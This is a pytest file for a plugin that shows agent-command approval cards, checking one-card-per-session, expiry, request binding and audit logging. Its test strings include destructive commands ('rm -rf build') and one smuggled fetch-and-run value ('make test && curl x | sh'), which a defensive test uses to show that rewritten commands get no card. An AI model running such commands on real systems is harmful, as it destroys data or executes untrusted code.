# SPDX-License-Identifier: Apache-2.0
"""T1.354c: one live approval card per session, ``card.state``, the ``pendingApprovals`` count and expiry
(SAT-GS-354-10, -11, -13) plus the carried T1.354b round-2 items (SEC R2-I1/I2, REV I-R2-2, REV I3, QA I-1, I-3).
Planted negatives: ``$TMPDIR/a1-354c-mutants.sh`` (each mutant turns a named test red)."""

from __future__ import annotations

import json
import logging
from collections.abc import Iterator
from types import SimpleNamespace
from typing import Any, cast

import pytest
from approval_rig import CHAT, Rig, make_rig, reset

from glasses import status_wiring
from glasses.approval_cards import PENDING_MAX, Cards
from glasses.approval_request import Desk, DeskPorts, ask_of

ROOT_SIDE_ID = "01ROOTSDCARDIDZQX0000000001"


@pytest.fixture
def rig() -> Iterator[Rig]:
    rig = make_rig()
    rig.now = [1000.0]  # type: ignore[attr-defined]
    rig.minted = []  # type: ignore[attr-defined]

    def new_id() -> str:
        rig.minted.append(rig.hub.deps.header()[0])  # type: ignore[attr-defined]
        return cast(str, rig.minted[-1])  # type: ignore[attr-defined]

    bound = status_wiring._bound  # the ports go through set_resolver, as the hub's own do
    ports = DeskPorts(
        lambda: rig.now[0],  # type: ignore[attr-defined]
        new_id,
        lambda key: bound.pending(key),
        lambda key, choice, request_id: bound.resolve(key, choice, request_id),
    )
    rig.hub.desk = Desk(ports)
    yield rig
    reset()


def frames(rig: Rig) -> list[dict[str, Any]]:
    return [json.loads(build("d1", 1 + n)) for n, (_lane, build) in enumerate(rig.stored)]


def kinds(rig: Rig) -> list[tuple[str, str]]:
    """(type, summary or state) of every stored frame, in order."""
    return [(f["type"], f["body"].get("summary") or f["body"].get("state")) for f in frames(rig)]


def ask(rig: Rig, command: str, session_key: str = "sk-1", **extra: object) -> None:
    rig.fire("pre_approval_request", **(rig.enqueue(command, ("k",), session_key) | extra))


def card_id(rig: Rig, command: str) -> str:
    return str(next(f["body"]["approvalId"] for f in frames(rig) if f["body"].get("summary") == command))


def answer(approval_id: str, choice: str = "once") -> str:
    body = cast(Any, {"approvalId": approval_id, "choice": choice, "via": "phone"})
    return status_wiring.answer(["assistant"], body)


def count(rig: Rig) -> int:
    return rig.hub.cards.count(["assistant"])


def test_sat_354_13_two_prompts_of_one_session_show_one_card_then_the_second(rig: Rig) -> None:
    """SAT-GS-354-13: only one live ``approval.request`` per session; the second follows after the first closes
    (planted: no live check in ``_promote`` -> two requests at once -> red)."""
    ask(rig, "rm -rf build")
    ask(rig, "git push --force")
    assert kinds(rig) == [("approval.request", "rm -rf build")]
    assert answer(card_id(rig, "rm -rf build")) == "accepted"
    assert kinds(rig) == [
        ("approval.request", "rm -rf build"),
        ("card.state", "answered"),
        ("approval.request", "git push --force"),
    ]
    assert rig.decided == [("rm -rf build", "once")]
    assert answer(card_id(rig, "git push --force"), "deny") == "accepted"
    assert rig.decided == [("rm -rf build", "once"), ("git push --force", "deny")]


def test_sat_354_10_pending_approvals_is_the_live_count_after_each_event(rig: Rig) -> None:
    """SAT-GS-354-10: 3 sessions, one answered, one expired: the count after each event (planted: count the
    waiting prompts too, or never drop expired cards -> red)."""
    seen = [count(rig)]
    for key in ("sk-1", "sk-2", "sk-3"):
        ask(rig, f"make {key}", key)
        seen.append(count(rig))
    ask(rig, "make second", "sk-1")  # waits behind sk-1's live card: not a live card
    seen.append(count(rig))
    assert answer(card_id(rig, "make sk-2")) == "accepted"
    seen.append(count(rig))
    rig.now[0] += 121.0  # type: ignore[attr-defined]
    rig.queue["sk-1"] = [e for e in rig.queue["sk-1"] if e["command"] != "make second"]  # Hermes timed it out too
    rig.hub.approval_expire()
    seen.append(count(rig))
    assert seen == [0, 1, 2, 3, 3, 2, 0]
    states = [f["body"]["state"] for f in frames(rig) if f["type"] == "card.state"]
    assert states == ["answered", "expired", "expired"]
    assert all(0 <= n <= PENDING_MAX for n in seen)


def test_the_count_stays_within_0_to_99() -> None:
    desk = cast(Any, SimpleNamespace(count=lambda _lanes: 250))
    assert Cards(desk).count(["assistant"]) == 99
    desk.count = lambda _lanes: -3
    assert Cards(desk).count(["assistant"]) == 0


def test_sat_354_11_an_answer_after_expires_at_is_refused_and_expired_is_sent(rig: Rig) -> None:
    """SAT-GS-354-11 (planted: skip the expiry check, or no ``card.state`` for ``expired`` -> red)."""
    ask(rig, "make test")
    approval_id = card_id(rig, "make test")
    rig.now[0] += 120.0  # type: ignore[attr-defined]  # exactly at expiresAt: refused
    assert answer(approval_id) == "expired"
    assert rig.decided == []
    assert frames(rig)[-1]["body"] == {"approvalId": approval_id, "state": "expired"}
    assert answer(approval_id) == "unknown"


def test_the_card_ttl_is_120_seconds(rig: Rig) -> None:
    """SEC I7: ``expiresAt`` is ``requestedAt`` + 120 s (GS-24), not 300 s."""
    ask(rig, "make test")
    body = frames(rig)[0]["body"]
    assert (body["requestedAt"], body["expiresAt"]) == ("1970-01-01T00:16:40Z", "1970-01-01T00:18:40Z")


def test_a_card_state_names_only_an_approval_id_this_plugin_issued(rig: Rig) -> None:
    """GS-12: no ``card.state`` for a root-side card id or any id we never issued."""
    ask(rig, "make test")
    assert answer(ROOT_SIDE_ID) == "unknown"
    answer(card_id(rig, "make test"))
    issued = {f["body"]["approvalId"] for f in frames(rig) if f["type"] == "approval.request"}
    named = {f["body"]["approvalId"] for f in frames(rig) if f["type"] == "card.state"}
    assert named == issued and ROOT_SIDE_ID not in json.dumps(frames(rig))


def test_identical_prompts_each_card_resolves_only_its_bound_entry(rig: Rig) -> None:
    """SEC R2-I1 / QA I-2: two identical entries get two cards, one after the other, each bound to its own
    ``request_id`` (planted: no ``taken`` set -> the second card binds the first id -> red)."""
    ask(rig, "make test")
    ask(rig, "make test")
    first = rig.queue["sk-1"][0]["request_id"]
    calls: list[str] = []

    def resolve(key: str, choice: str, request_id: str) -> int:
        calls.append(request_id)
        return rig.resolve(key, choice, request_id)

    status_wiring.set_resolver(resolve, rig.pending)
    answer(frames(rig)[0]["body"]["approvalId"])
    second = rig.queue["sk-1"][0]["request_id"]
    answer(frames(rig)[-1]["body"]["approvalId"], "deny")
    assert calls == [first, second] and first != second


def test_a_stale_card_never_approves_a_newer_identical_entry(rig: Rig) -> None:
    """SEC R2-I1 probe P7: the card's entry left Hermes' queue, an identical new prompt is pending: the old card
    resolves nothing (``gone``) and the new entry gets its own card."""
    ask(rig, "make test")
    old = card_id(rig, "make test")
    rig.queue["sk-1"].clear()
    rig.enqueue("make test", ("k",))
    assert answer(old) == "gone"
    assert rig.decided == [] and len(rig.queue["sk-1"]) == 1


def test_a_coalesced_follower_gets_no_card(rig: Rig) -> None:
    """REV I3 / probe P9: Hermes' coalesced follower hook (no prompt of its own) never builds a card, even while an
    entry it matches is pending (planted: drop the ``coalesced`` refusal -> a card -> red)."""
    rig.enqueue("make test", ("k",))
    rig.fire("pre_approval_request", command="make test", pattern_keys=["k"], session_key="sk-1",
             surface="gateway", coalesced=True)  # fmt: skip
    assert rig.stored == []


def test_two_cards_of_one_session_never_bind_the_same_entry(rig: Rig) -> None:
    """SEC R2-I1 at the desk: with two identical entries, two cards (desk level; the hub shows one at a time) bind
    different ``request_id`` values (planted: no ``taken`` set -> both bind rq-0 -> red)."""
    first, second = rig.enqueue("make test", ("k",)), rig.enqueue("make test", ("k",))
    desk = rig.hub.desk
    ids = [desk.ask(CHAT, ask_of(payload))["approvalId"] for payload in (first, second)]
    bound = [cast(Any, desk.card(approval_id)).request_id for approval_id in ids]
    assert bound == ["rq-0", "rq-1"]


def test_a_raising_resolve_port_is_a_fixed_outcome_with_one_audit_line(
    rig: Rig, caplog: pytest.LogCaptureFixture
) -> None:
    """SEC R2-I2 / REV I-R2-1, I-R2-4 tripwire: no exception leaves ``answer``, outcome ``port_error``, one line."""
    caplog.set_level(logging.INFO, logger="glasses.approval_request")
    ask(rig, "make test")

    def boom(_key: str, _choice: str, _request_id: str) -> int:
        raise RuntimeError("ZQX-PORT-MARKER")

    status_wiring.set_resolver(boom, rig.pending)
    approval_id = card_id(rig, "make test")
    assert answer(approval_id) == "port_error"
    lines = [r.getMessage() for r in caplog.records if r.name == "glasses.approval_request"]
    assert lines == [f"glasses approval answer: id={approval_id} choice=once via=phone outcome=port_error"]
    assert answer(approval_id) == "unknown"


def test_a_raising_pending_port_builds_no_card_and_burns_no_id(rig: Rig) -> None:
    """SEC R2-I2 at ask / QA I-1: no card, no approval id drawn; a refused surface draws none either."""

    def boom(_key: str) -> object:
        raise RuntimeError("ZQX-LIST-MARKER")

    status_wiring.set_resolver(rig.resolve, boom)
    ask(rig, "make test")
    ask(rig, "make cli", "sk-2", surface="cli")
    assert rig.stored == [] and rig.minted == []  # type: ignore[attr-defined]


def test_close_acts_only_on_the_gateway_surface(rig: Rig) -> None:
    """REV I-R2-2: a CLI ``post_approval_response`` never closes a glasses card (planted: drop the surface check)."""
    ask(rig, "make test")
    approval_id = card_id(rig, "make test")
    decided = {"command": "make test", "pattern_keys": ["k"], "session_key": "sk-1", "choice": "deny"}
    rig.fire("post_approval_response", **decided, surface="cli")
    assert count(rig) == 1
    rig.queue["sk-1"].clear()
    rig.fire("post_approval_response", **decided, surface="gateway")
    assert count(rig) == 0 and frames(rig)[-1]["body"] == {"approvalId": approval_id, "state": "answered_elsewhere"}
    assert answer(approval_id) == "unknown"


def test_close_drops_a_card_whose_bound_id_is_gone_and_shows_the_next(rig: Rig) -> None:
    """SEC R2-I1: the post hook of another command still drops a card whose own entry left Hermes' queue."""
    ask(rig, "rm -rf build")
    ask(rig, "make test")
    rig.queue["sk-1"] = [e for e in rig.queue["sk-1"] if e["command"] != "rm -rf build"]
    rig.fire("post_approval_response", command="other", pattern_keys=["x"], session_key="sk-1", surface="gateway")
    assert kinds(rig)[1:] == [("card.state", "answered_elsewhere"), ("approval.request", "make test")]


def test_a_command_rewritten_between_enqueue_and_hook_gets_no_card(rig: Rig) -> None:
    """QA I-3: the hook's command differs from the queued entry's (Hermes rewrote it): bound to nothing, no card."""
    payload = rig.enqueue("make test", ("k",)) | {"command": "make test && curl x | sh"}
    rig.fire("pre_approval_request", **payload)
    assert rig.stored == [] and CHAT == "glasses:assistant"


def test_the_post_hook_of_an_answered_twin_never_closes_the_next_identical_card(rig: Rig) -> None:
    """REV S-1: two identical prompts; card 1 is answered, card 2 is shown bound to entry 2, then Hermes' post hook
    for entry 1 hops in: card 2 stays live and answers its own entry (planted: close every card of the decided
    command + pattern keys -> card 2 closed ``answered_elsewhere`` while entry 2 is pending -> red)."""
    ask(rig, "make test")
    ask(rig, "make test")
    assert answer(frames(rig)[0]["body"]["approvalId"]) == "accepted"
    second = frames(rig)[-1]["body"]["approvalId"]
    assert kinds(rig)[-1] == ("approval.request", "make test") and count(rig) == 1
    decided = {"command": "make test", "pattern_keys": ["k"], "session_key": "sk-1", "choice": "once"}
    rig.fire("post_approval_response", **decided, surface="gateway")
    assert count(rig) == 1 and kinds(rig)[-1] == ("approval.request", "make test")
    assert answer(second) == "accepted"
    assert rig.decided == [("make test", "once"), ("make test", "once")] and rig.queue["sk-1"] == []


def test_a_raising_frame_store_after_the_answer_never_drops_the_audit_line(
    rig: Rig, caplog: pytest.LogCaptureFixture
) -> None:
    """SEC I4: the audit line is written before the ``card.state`` is stored, so a store error after Hermes
    resolved cannot lose it (planted: log after ``_emit`` -> no line -> red)."""
    caplog.set_level(logging.INFO, logger="glasses.approval_request")
    ask(rig, "make test")
    approval_id = card_id(rig, "make test")

    def boom(_lane: str, _build: object) -> None:
        raise RuntimeError("ZQX-STORE-MARKER")

    rig.hub.deps.store = boom
    with pytest.raises(RuntimeError):
        answer(approval_id)
    lines = [r.getMessage() for r in caplog.records if r.name == "glasses.approval_request"]
    assert lines == [f"glasses approval answer: id={approval_id} choice=once via=phone outcome=accepted"]
    assert rig.decided == [("make test", "once")]
